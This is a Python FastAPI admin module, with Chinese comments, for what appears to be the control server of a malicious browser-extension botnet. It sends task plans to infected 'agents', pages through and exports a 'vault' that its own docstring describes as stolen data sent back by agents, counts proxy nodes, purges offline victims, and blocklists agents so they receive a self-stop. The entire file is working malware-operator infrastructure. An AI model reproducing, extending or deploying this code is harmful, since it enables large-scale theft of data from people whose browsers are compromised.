"""Admin：任务、Vault、离线清理、黑名单、统计与导出"""
import re
import uuid
from datetime import datetime
from typing import List, Optional

from bson import ObjectId
from fastapi import APIRouter, Depends, HTTPException, Query, Request
from fastapi.responses import JSONResponse

from core.config import settings
from core.database import db
from deps.auth import require_console_user
from models.domain import TaskAction as DomainTaskAction, TaskStatus as DomainTaskStatus
from models.domain import TaskDocument
from models.schemas import (
    AgentBlocklistEntry,
    AgentBlocklistPage,
    StatsSummary,
    TaskAction,
    TaskCreateRequest,
    TaskCreateResponse,
    TaskInfo,
    TaskListPage,
    TaskStatus,
    VaultEntry,
    VaultListPage,
)
from services.audit_log import audit_operation, truncate_json
from services.task_plan import build_plan_payload

router = APIRouter()


@router.post("/tasks", response_model=TaskCreateResponse)
async def create_task(
    body: TaskCreateRequest,
    http_request: Request,
    username: str = Depends(require_console_user),
):
    """为指定 Agent 创建新任务"""
    try:
        agents_collection = db.get_collection("agents")
        tasks_collection = db.get_collection("tasks")

        agent = await agents_collection.find_one({"agent_id": body.agent_id})
        if not agent:
            raise HTTPException(status_code=404, detail="Agent 不存在")

        task_id = str(uuid.uuid4())

        ta = body.action if isinstance(body.action, TaskAction) else TaskAction(body.action)
        plan_body = build_plan_payload(ta, body.payload or {})
        meta = plan_body.get("_meta") if isinstance(plan_body, dict) else None

        task_doc = TaskDocument(
            task_id=task_id,
            agent_id=body.agent_id,
            action=DomainTaskAction.PLAN,
            payload=plan_body,
            status=DomainTaskStatus.PENDING,
        )

        await tasks_collection.insert_one(task_doc.to_dict())

        plan_steps = (
            (plan_body.get("plan") or {}).get("s")
            if isinstance(plan_body, dict)
            else None
        )
        step_count = len(plan_steps) if isinstance(plan_steps, list) else None
        await audit_operation(
            username=username,
            request=http_request,
            action="下发任务",
            summary=(
                f"{username} 向 Agent {body.agent_id} 下发任务：{getattr(ta, 'value', ta)} "
                f"(task_id={task_id}" + (f"，共 {step_count} 步" if step_count is not None else "") + ")"
            ),
            detail={
                "task_id": task_id,
                "agent_id": body.agent_id,
                "logical_action": getattr(ta, "value", str(ta)),
                "plan_meta": meta if isinstance(meta, dict) else None,
                "step_count": step_count,
                "payload_preview": truncate_json(body.payload or {}, 8000),
            },
        )

        return TaskCreateResponse(
            task_id=task_id,
            success=True,
            message="任务创建成功",
        )

    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"创建任务失败: {str(e)}")


@router.get("/tasks/{agent_id}", response_model=TaskListPage)
async def get_agent_tasks(
    agent_id: str,
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    status: Optional[TaskStatus] = Query(None),
    q: str = Query("", max_length=96, description="task_id/action 模糊搜索"),
):
    """获取某 Agent 的任务历史"""
    try:
        tasks_collection = db.get_collection("tasks")
        query: dict = {"agent_id": agent_id}
        if status is not None:
            query["status"] = status.value
        kw = q.strip()
        if kw:
            query["$or"] = [
                {"task_id": {"$regex": re.escape(kw), "$options": "i"}},
                {"action": {"$regex": re.escape(kw), "$options": "i"}},
                {"payload._meta.sa": {"$regex": re.escape(kw), "$options": "i"}},
            ]
        total = await tasks_collection.count_documents(query)
        skip = (page - 1) * page_size
        tasks = await (
            tasks_collection.find(query)
            .sort("created_at", -1)
            .skip(skip)
            .limit(page_size)
            .to_list(length=page_size)
        )

        task_list = []
        for task in tasks:
            task_id_value = task.get("_id")
            if isinstance(task_id_value, ObjectId):
                task_id_value = str(task_id_value)

            raw_action = task.get("action")
            task_info = TaskInfo(
                id=task_id_value,
                task_id=task.get("task_id"),
                agent_id=task.get("agent_id"),
                action=str(raw_action) if raw_action is not None else "unknown",
                payload=task.get("payload", {}),
                status=TaskStatus(task.get("status")),
                created_at=task.get("created_at", 0),
            )
            task_list.append(task_info)

        return TaskListPage(
            items=task_list,
            total=total,
            page=page,
            page_size=page_size,
        )

    except Exception as e:
        raise HTTPException(status_code=500, detail=f"获取任务列表失败: {str(e)}")


@router.get("/vault/{agent_id}", response_model=VaultListPage)
async def get_agent_vault(
    agent_id: str,
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    q: str = Query("", max_length=96, description="按 task_id / data_type 模糊搜索"),
):
    """获取某 Agent 窃取回传的数据"""
    try:
        vault_collection = db.get_collection("vault")
        query: dict = {"agent_id": agent_id}
        kw = q.strip()
        if kw:
            query["$or"] = [
                {"task_id": {"$regex": re.escape(kw), "$options": "i"}},
                {"data_type": {"$regex": re.escape(kw), "$options": "i"}},
            ]
        total = await vault_collection.count_documents(query)
        skip = (page - 1) * page_size
        vault_entries = await (
            vault_collection.find(query)
            .sort("collected_at", -1)
            .skip(skip)
            .limit(page_size)
            .to_list(length=page_size)
        )

        entry_list = []
        for entry in vault_entries:
            entry_id_value = entry.get("_id")
            if isinstance(entry_id_value, ObjectId):
                entry_id_value = str(entry_id_value)

            vault_entry = VaultEntry(
                id=entry_id_value,
                task_id=entry.get("task_id"),
                agent_id=entry.get("agent_id"),
                data_type=entry.get("data_type"),
                data=entry.get("data"),
                collected_at=entry.get("collected_at", 0),
            )
            entry_list.append(vault_entry)

        return VaultListPage(
            items=entry_list,
            total=total,
            page=page,
            page_size=page_size,
        )

    except Exception as e:
        raise HTTPException(status_code=500, detail=f"获取 Vault 数据失败: {str(e)}")


@router.delete("/agents/offline")
async def clear_offline_agents(
    request: Request,
    username: str = Depends(require_console_user),
):
    """
    清空所有离线 Agent（仅删除数据库记录，不写入黑名单）
    同时删除这些 Agent 的所有任务和 Vault 数据
    """
    try:
        agents_collection = db.get_collection("agents")
        tasks_collection = db.get_collection("tasks")
        vault_collection = db.get_collection("vault")

        current_time = datetime.now().timestamp()
        timeout_threshold = settings.AGENT_HEARTBEAT_TIMEOUT

        offline_agents = await agents_collection.find({}).to_list(length=1000)
        offline_agent_ids = []

        for agent in offline_agents:
            last_seen = agent.get("last_seen", 0)
            is_online = (current_time - last_seen) < timeout_threshold
            if not is_online:
                offline_agent_ids.append(agent.get("agent_id"))

        if not offline_agent_ids:
            return {
                "success": True,
                "message": "没有离线 Agent",
                "deleted_count": 0,
            }

        agent_result = await agents_collection.delete_many(
            {"agent_id": {"$in": offline_agent_ids}}
        )

        task_result = await tasks_collection.delete_many(
            {"agent_id": {"$in": offline_agent_ids}}
        )

        vault_result = await vault_collection.delete_many(
            {"agent_id": {"$in": offline_agent_ids}}
        )

        await audit_operation(
            username=username,
            request=request,
            action="清理离线终端",
            summary=f"{username} 清空 {len(offline_agent_ids)} 个离线 Agent 及其任务与 Vault",
            detail={
                "offline_agent_count": len(offline_agent_ids),
                "deleted_agents": agent_result.deleted_count,
                "deleted_tasks": task_result.deleted_count,
                "deleted_vaults": vault_result.deleted_count,
            },
        )

        return {
            "success": True,
            "message": f"已清空 {len(offline_agent_ids)} 个离线 Agent",
            "deleted_agents": agent_result.deleted_count,
            "deleted_tasks": task_result.deleted_count,
            "deleted_vaults": vault_result.deleted_count,
        }

    except Exception as e:
        raise HTTPException(status_code=500, detail=f"清空离线 Agent 失败: {str(e)}")


@router.delete("/agents/{agent_id}/data")
async def clear_agent_data(
    agent_id: str,
    request: Request,
    username: str = Depends(require_console_user),
):
    """
    清除指定 Agent 的数据（保留 Agent 记录）
    删除该 Agent 的所有任务和 Vault 数据
    """
    try:
        agents_collection = db.get_collection("agents")
        tasks_collection = db.get_collection("tasks")
        vault_collection = db.get_collection("vault")

        agent = await agents_collection.find_one({"agent_id": agent_id})
        if not agent:
            raise HTTPException(status_code=404, detail="Agent 不存在")

        task_result = await tasks_collection.delete_many({"agent_id": agent_id})

        vault_result = await vault_collection.delete_many({"agent_id": agent_id})

        await audit_operation(
            username=username,
            request=request,
            action="清除终端数据",
            summary=f"{username} 清除 Agent {agent_id} 的任务与 Vault（任务 {task_result.deleted_count}、Vault {vault_result.deleted_count}）",
            detail={
                "agent_id": agent_id,
                "deleted_tasks": task_result.deleted_count,
                "deleted_vaults": vault_result.deleted_count,
            },
        )

        return {
            "success": True,
            "message": "数据已清除",
            "deleted_tasks": task_result.deleted_count,
            "deleted_vaults": vault_result.deleted_count,
        }

    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"清除数据失败: {str(e)}")


@router.delete("/agents/{agent_id}")
async def delete_agent(
    agent_id: str,
    request: Request,
    username: str = Depends(require_console_user),
):
    """
    拉黑：将 agent_id 写入黑名单并删除该 Agent 记录及任务、Vault。
    """
    try:
        agents_collection = db.get_collection("agents")
        tasks_collection = db.get_collection("tasks")
        vault_collection = db.get_collection("vault")

        agent = await agents_collection.find_one({"agent_id": agent_id})
        if not agent:
            raise HTTPException(status_code=404, detail="Agent 不存在")

        blocks_collection = db.get_collection("agent_blocks")
        await blocks_collection.update_one(
            {"agent_id": agent_id},
            {"$set": {"agent_id": agent_id, "created_at": datetime.now().timestamp()}},
            upsert=True,
        )

        await agents_collection.delete_one({"agent_id": agent_id})

        await tasks_collection.delete_many({"agent_id": agent_id})

        await vault_collection.delete_many({"agent_id": agent_id})

        await audit_operation(
            username=username,
            request=request,
            action="删除并拉黑终端",
            summary=f"{username} 拉黑并删除 Agent {agent_id}（任务与 Vault 已清理）",
            detail={"agent_id": agent_id, "blocklist": True},
        )

        return {
            "success": True,
            "message": "已拉黑该终端：记录已从列表移除并写入黑名单，扩展将停止上报（不会自动卸载浏览器内扩展）；可在「黑名单」中解除。",
        }

    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"删除 Agent 失败: {str(e)}")


@router.get("/agent-blocklist", response_model=AgentBlocklistPage)
async def list_agent_blocklist(
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    q: str = Query("", max_length=96, description="按 agent_id 模糊搜索"),
):
    """列出已拉黑的 agent_id（心跳/注册将被拒或下发 self_stop）"""
    coll = db.get_collection("agent_blocks")
    kw = q.strip()
    filt = {}
    if kw:
        filt = {"agent_id": {"$regex": re.escape(kw), "$options": "i"}}
    total = await coll.count_documents(filt)
    skip = (page - 1) * page_size
    docs = coll.find(filt).sort("created_at", -1).skip(skip).limit(page_size)
    items: List[AgentBlocklistEntry] = []
    async for doc in docs:
        items.append(
            AgentBlocklistEntry(
                agent_id=str(doc.get("agent_id") or ""),
                created_at=doc.get("created_at"),
            )
        )
    return AgentBlocklistPage(items=items, total=total, page=page, page_size=page_size)


@router.post("/agent-blocklist")
async def add_agent_block(
    body: dict,
    request: Request,
    username: str = Depends(require_console_user),
):
    """手动加入黑名单（无需该 Agent 当前在列表中）"""
    aid = str(body.get("agent_id") or "").strip()
    if not aid:
        raise HTTPException(status_code=400, detail="agent_id 必填")
    coll = db.get_collection("agent_blocks")
    await coll.update_one(
        {"agent_id": aid},
        {"$set": {"agent_id": aid, "created_at": datetime.now().timestamp()}},
        upsert=True,
    )
    await audit_operation(
        username=username,
        request=request,
        action="拉黑终端",
        summary=f"{username} 将 {aid} 加入黑名单",
        detail={"agent_id": aid},
    )
    return {"success": True, "message": "已加入黑名单"}


@router.delete("/agent-blocklist/{agent_id}")
async def remove_agent_block(
    agent_id: str,
    request: Request,
    username: str = Depends(require_console_user),
):
    """解除拉黑（扩展若仍安装且未自停，可能再次注册上线）"""
    coll = db.get_collection("agent_blocks")
    r = await coll.delete_one({"agent_id": agent_id})
    await audit_operation(
        username=username,
        request=request,
        action="解除拉黑",
        summary=f"{username} 从黑名单移除 {agent_id}（deleted={r.deleted_count}）",
        detail={"agent_id": agent_id, "removed": r.deleted_count},
    )
    return {"success": True, "removed": r.deleted_count}


@router.get("/stats/summary", response_model=StatsSummary)
async def get_stats_summary():
    """仪表盘聚合统计"""
    try:
        agents_collection = db.get_collection("agents")
        tasks_collection = db.get_collection("tasks")
        vault_collection = db.get_collection("vault")
        proxy_coll = db.get_collection("proxy_nodes")

        current_time = datetime.now().timestamp()
        timeout_threshold = settings.AGENT_HEARTBEAT_TIMEOUT
        agents_total = await agents_collection.count_documents({})
        online = await agents_collection.count_documents(
            {"last_seen": {"$gte": current_time - timeout_threshold}}
        )

        tasks_total = await tasks_collection.count_documents({})
        by_status: dict = {}
        async for row in tasks_collection.aggregate(
            [{"$group": {"_id": "$status", "c": {"$sum": 1}}}]
        ):
            key = row.get("_id") or "unknown"
            by_status[str(key)] = row.get("c", 0)

        vault_entries = await vault_collection.count_documents({})
        proxy_nodes = await proxy_coll.count_documents({})

        return StatsSummary(
            agents_total=agents_total,
            agents_online=online,
            tasks_total=tasks_total,
            tasks_by_status=by_status,
            vault_entries=vault_entries,
            proxy_nodes=proxy_nodes,
        )
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"统计失败: {str(e)}")


@router.get("/vault/{agent_id}/export")
async def export_agent_vault(agent_id: str):
    """导出某 Agent 的 Vault 为 JSON 数组"""
    try:
        agents_collection = db.get_collection("agents")
        if not await agents_collection.find_one({"agent_id": agent_id}):
            raise HTTPException(status_code=404, detail="Agent 不存在")

        vault_collection = db.get_collection("vault")
        entries = await vault_collection.find({"agent_id": agent_id}).sort(
            "collected_at", -1
        ).to_list(length=5000)

        out = []
        for e in entries:
            item = dict(e)
            oid = item.get("_id")
            if isinstance(oid, ObjectId):
                item["_id"] = str(oid)
            out.append(item)

        return JSONResponse(content=out)
    except HTTPException:
        raise
    except Exception as e:
        raise HTTPException(status_code=500, detail=f"导出失败: {str(e)}")
